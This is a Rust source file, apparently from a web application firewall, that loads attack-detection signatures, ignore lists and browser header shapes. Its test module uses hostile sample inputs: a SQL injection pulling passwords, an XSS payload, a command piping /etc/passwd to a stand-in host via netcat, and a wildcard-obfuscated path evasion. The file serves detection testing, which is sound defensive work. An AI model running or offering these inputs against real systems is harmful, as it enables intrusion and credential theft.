//! The signature part of the model file: what to look for in a value, and what
//! to ignore where. Port of Signatures.cc.

use crate::preconditions::Preconditions;
use crate::regex::{Set, Single};
use serde_json::Value;
use std::collections::{BTreeMap, BTreeSet};

/// Keywords and pattern groups that do not count in one kind of place.
pub struct Ignored {
    pub keywords: BTreeSet<String>,
    pub patterns: BTreeSet<String>,
}

pub struct Signatures {
    pub preconditions: Preconditions,
    /// Single words and symbols that attacks are made of.
    pub words: Set,
    /// Words that are strong evidence on their own.
    pub specific_accuracy: Set,
    /// Longer constructs; only looked for once a value is already suspicious.
    pub patterns: Set,

    pub un_escape: Single,
    pub quotes_evasion: Single,
    pub comment_evasion: Single,
    pub quotes_space_evasion: Single,
    pub allowed_text: Single,
    pub long_text: Single,
    pub no_spaces_long_value: Single,

    pub ignored_globally: Ignored,
    pub ignored_in_url: Ignored,
    pub ignored_in_headers: Ignored,
    /// A URL or header value matching this is not scanned at all.
    pub url_ignored: Single,
    pub header_ignored: Single,
    pub ignored_for_no_spaces_long_value: BTreeSet<String>,

    /// Parameter name to the keywords that mean nothing in it.
    pub filter_parameters: BTreeMap<String, Vec<String>>,
    /// Keyword or pattern group to the kinds of attack it belongs to.
    pub attack_types: BTreeMap<String, Vec<String>>,
    pub remove_keywords_always: BTreeSet<String>,
    /// Pattern groups that say nothing when found in binary data. Matched against
    /// the whole group name.
    pub binary_data_filter: Single,
    /// Pattern groups that say nothing when found in WAP binary XML. Matched
    /// against the whole group name.
    pub wbxml_data_filter: Single,

    /// Cuts a `|`-separated list into its items.
    pub pipe_split: Single,
    /// Cuts a `;`-separated list into its items.
    pub semicolon_split: Single,
    /// The start of a value serialised by PHP.
    pub php_serialize_identifier: Single,
    /// A page of HTML.
    pub html: Single,
    /// Scheme, host, port and path of a URL, as four groups.
    pub uri_parser: Single,
    /// A Confluence macro, which starts like JSON and is not. Matched against
    /// the whole value, with a dot that matches line ends as in Boost.
    pub confluence_macro: Single,
    /// The first bytes of known binary formats.
    pub format_magic_binary: Single,
    /// Kind of content (`html_input`, `pipes`, ...) to what a value of that
    /// kind looks like.
    pub params_type: BTreeMap<String, Single>,
    /// Header names and values that are not worth scanning.
    /// Well-known headers and what their values normally look like. A value that
    /// fits is not scanned.
    pub headers: Vec<(String, Single)>,
    pub good_header_name: Single,
    pub good_header_value: Single,
    pub user_agent_prefix: Single,
}

fn text<'a>(v: &'a Value, key: &str) -> Result<&'a str, String> {
    v[key].as_str().ok_or_else(|| format!("model: '{key}' is missing or not a string"))
}

fn strings(v: &Value, what: &str) -> Result<Vec<String>, String> {
    v.as_array()
        .ok_or_else(|| format!("model: '{what}' is missing or not a list"))?
        .iter()
        .map(|item| item.as_str().map(str::to_string).ok_or_else(|| format!("model: '{what}' holds a non-string")))
        .collect()
}

fn string_lists(v: &Value, what: &str) -> Result<BTreeMap<String, Vec<String>>, String> {
    v.as_object()
        .ok_or_else(|| format!("model: '{what}' is missing or not an object"))?
        .iter()
        .map(|(key, list)| Ok((key.clone(), strings(list, what)?)))
        .collect()
}

fn regex_map(v: &Value, what: &str) -> Result<BTreeMap<String, Single>, String> {
    v.as_object()
        .ok_or_else(|| format!("model: '{what}' is missing or not an object"))?
        .iter()
        .map(|(name, pattern)| {
            let pattern = pattern.as_str().ok_or_else(|| format!("model: '{what}' holds a non-string"))?;
            Ok((name.clone(), Single::new(pattern)?))
        })
        .collect()
}

fn ignored(v: &Value, what: &str) -> Result<Ignored, String> {
    Ok(Ignored {
        keywords: strings(&v["keys"], what)?.into_iter().collect(),
        patterns: strings(&v["patterns"], what)?.into_iter().collect(),
    })
}

/// Not in the model, which predates them: headers browsers set by themselves,
/// with a fixed vocabulary or a strict structure. Their values are words such
/// as `style` or `script` that read like fragments of an attack, so scanning
/// them blocks real browsers; a value of any other shape is still scanned.
const BROWSER_HEADERS: &[(&str, &str)] = &[
    ("sec-fetch-dest", r"^(audio|audioworklet|document|embed|empty|fencedframe|font|frame|iframe|image|json|manifest|object|paintworklet|report|script|serviceworker|sharedworker|style|track|video|webidentity|worker|xslt)$"),
    ("sec-fetch-mode", r"^(cors|navigate|no-cors|same-origin|websocket)$"),
    ("sec-fetch-site", r"^(cross-site|same-origin|same-site|none)$"),
    ("sec-fetch-user", r"^\?[01]$"),
    ("sec-fetch-storage-access", r"^(none|inactive|active)$"),
    ("sec-purpose", r"^(prefetch|prerender)(;\s*(prerender|anonymous-client-ip))*$"),
    ("purpose", r"^(prefetch|prerender)$"),
    ("priority", r"^(u=[0-7])?(,\s*)?i?$"),
    ("sec-ch-ua-mobile", r"^\?[01]$"),
    ("sec-ch-ua-wow64", r"^\?[01]$"),
    ("sec-ch-ua-platform", r#"^"[A-Za-z0-9 ._-]{0,32}"$"#),
    ("sec-ch-ua-platform-version", r#"^"[0-9.]{0,24}"$"#),
    ("sec-ch-ua-arch", r#"^"[A-Za-z0-9_-]{0,16}"$"#),
    ("sec-ch-ua-bitness", r#"^"[0-9]{0,3}"$"#),
    ("sec-ch-ua-model", r#"^"[A-Za-z0-9 ._()+-]{0,64}"$"#),
    ("sec-ch-ua-full-version-list", r#"^("[^"<>\\]{1,64}";\s*v="[0-9.]{1,32}"(,\s*)?){1,8}$"#),
    ("sec-ch-prefers-color-scheme", r"^(light|dark)$"),
    ("sec-ch-prefers-reduced-motion", r"^(no-preference|reduce)$"),
    ("upgrade-insecure-requests", r"^1$"),
    ("dnt", r"^[01]$"),
    ("sec-gpc", r"^1$"),
];

/// The model's header shapes, and the browser headers it has none for.
fn with_browser_headers(mut headers: Vec<(String, Single)>) -> Result<Vec<(String, Single)>, String> {
    for (name, shape) in BROWSER_HEADERS {
        if !headers.iter().any(|(known, _)| known == name) {
            headers.push((name.to_string(), Single::new(shape)?));
        }
    }
    Ok(headers)
}

impl Signatures {
    /// Reads the `waap_signatures` object of the model.
    pub fn new(model: &Value) -> Result<Self, String> {
        let preconditions = Preconditions::new(model)?;
        let set = |key: &str| Set::new(&strings(&model[key], key)?, &preconditions);
        let single = |key: &str| Single::new(text(model, key)?);
        // the whole group name has to match, not a part of it
        let binary_data_filter = Single::new(&format!("^(?:{})$", text(model, "binary_data_kw_filter")?))?;

        Ok(Self {
            words: set("words_regex_list")?,
            specific_accuracy: set("specific_acuracy_keywords_regex_list")?,
            patterns: set("pattern_regex_list")?,
            un_escape: single("un_escape_pattern")?,
            quotes_evasion: single("quotes_ev_pattern")?,
            comment_evasion: single("comment_ev_pattern")?,
            quotes_space_evasion: single("quotes_space_ev_fast_reg")?,
            allowed_text: single("allowed_text_re")?,
            long_text: single("longtext_re")?,
            no_spaces_long_value: Single::new(r"^[^\s]{16,}$")?,
            ignored_globally: ignored(&model["global_ignored"], "global_ignored")?,
            ignored_in_url: ignored(&model["ignored_for_url"], "ignored_for_url")?,
            ignored_in_headers: ignored(&model["ignored_for_headers"], "ignored_for_headers")?,
            url_ignored: Single::new(text(&model["ignored_for_url"], "regex")?)?,
            header_ignored: Single::new(text(&model["ignored_for_headers"], "regex")?)?,
            ignored_for_no_spaces_long_value: strings(&model["ignored_for_nospace_long_value"], "ignored_for_nospace_long_value")?
                .into_iter()
                .collect(),
            filter_parameters: string_lists(&model["filter_parameters"], "filter_parameters")?,
            attack_types: string_lists(&model["attack_types_map"], "attack_types_map")?,
            remove_keywords_always: strings(&model["remove_keywords_always"], "remove_keywords_always")?.into_iter().collect(),
            binary_data_filter,
            wbxml_data_filter: Single::new(&format!("^(?:{})$", text(model, "wbxml_data_kw_filter")?))?,
            pipe_split: Single::new(r"([^|]*)\||([^|]+)|\|()")?,
            semicolon_split: Single::new(r"([\w\=\-\_\.\,\(\)\%]+?);|([\w\=\-\_\.\,\(\)\%]+)|;()")?,
            php_serialize_identifier: Single::new(r"^(N;)|^([ibdsOoCcRra]:\d+)")?,
            html: Single::new(r"(<(?>body|head)\b.*>(?>.|[\r\n]){0,400}){2}|<html")?,
            uri_parser: Single::new(r"(http|https)://([^/ :]+):?([^/ ]*)(/?[^ #?]*)")?,
            confluence_macro: Single::new(r#"(?s)\A(?:{[^"]+:(?>.+\|)+.+})\z"#)?,
            format_magic_binary: single("format_magic_binary_re")?,
            params_type: regex_map(&model["format_types_regex_list"], "format_types_regex_list")?,
            headers: model["headers_re"]
                .as_object()
                .ok_or("model: 'headers_re' is missing or not an object")?
                .iter()
                .map(|(name, pattern)| Ok((name.to_ascii_lowercase(), Single::new(pattern.as_str().ok_or("model: 'headers_re' holds a non-string")?)?)))
                .collect::<Result<Vec<_>, String>>()
                .and_then(with_browser_headers)?,
            good_header_name: single("good_header_name_re")?,
            good_header_value: single("good_header_value_re")?,
            user_agent_prefix: single("user_agent_prefix_re")?,
            preconditions,
        })
    }
}

#[cfg(test)]
pub(crate) use crate::model::test_model;

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn loads_the_real_model() {
        let Some(model) = test_model() else { return };
        let started = std::time::Instant::now();
        let s = Signatures::new(&model["waap_signatures"]).unwrap();
        eprintln!("signatures compiled in {:?}", started.elapsed());
        assert!(s.words.len() > 1000 && s.specific_accuracy.len() > 100 && s.patterns.len() > 50);
        assert!(s.attack_types.len() > 1000);
        assert!(s.ignored_in_url.keywords.len() + s.ignored_in_headers.keywords.len() > 0);

        // a plain word and a plain attack, through the literal scan and the regexes
        let scan = |value: &[u8]| {
            let words = s.preconditions.scan(value);
            let mut names: Vec<String> = [&s.specific_accuracy, &s.words]
                .iter()
                .flat_map(|set| set.find_all(value, &words, 5).0)
                .filter_map(|m| m.groups.get(1).map(|g| g.name.clone()))
                .collect();
            names.sort();
            names.dedup();
            names
        };
        assert_eq!(scan(b"hello"), Vec::<String>::new());
        let sqli = scan(b"1' or '1'='1' union select password from users--");
        eprintln!("{sqli:?}");
        assert!(sqli.len() >= 3, "{sqli:?}");
        // The literal scan only ever narrows: some signatures need several kinds of
        // character to be present, such as a slash and a wildcard.
        for value in [&b"1' or '1'='1' union select password from users--"[..], b"<script>alert(1)</script>", b"; cat /etc/passwd | nc evil 80"] {
            let words = s.preconditions.scan(value);
            for set in [&s.specific_accuracy, &s.words, &s.patterns] {
                let all = set.find_all_regexes(value, None, 5);
                assert!(set.find_all_regexes(value, Some(&words), 5).iter().all(|m| all.contains(m)));
            }
        }
        let wildcard = |value: &[u8]| {
            let words = s.preconditions.scan(value);
            s.patterns.find_all(value, &words, 5).0.iter().any(|m| m.groups[1].name.starts_with("evasion_wildcard"))
        };
        assert!(!wildcard(b"cat /etc/passwd"));
        assert!(wildcard(b"cat /e?c/p?sswd"));
    }
}
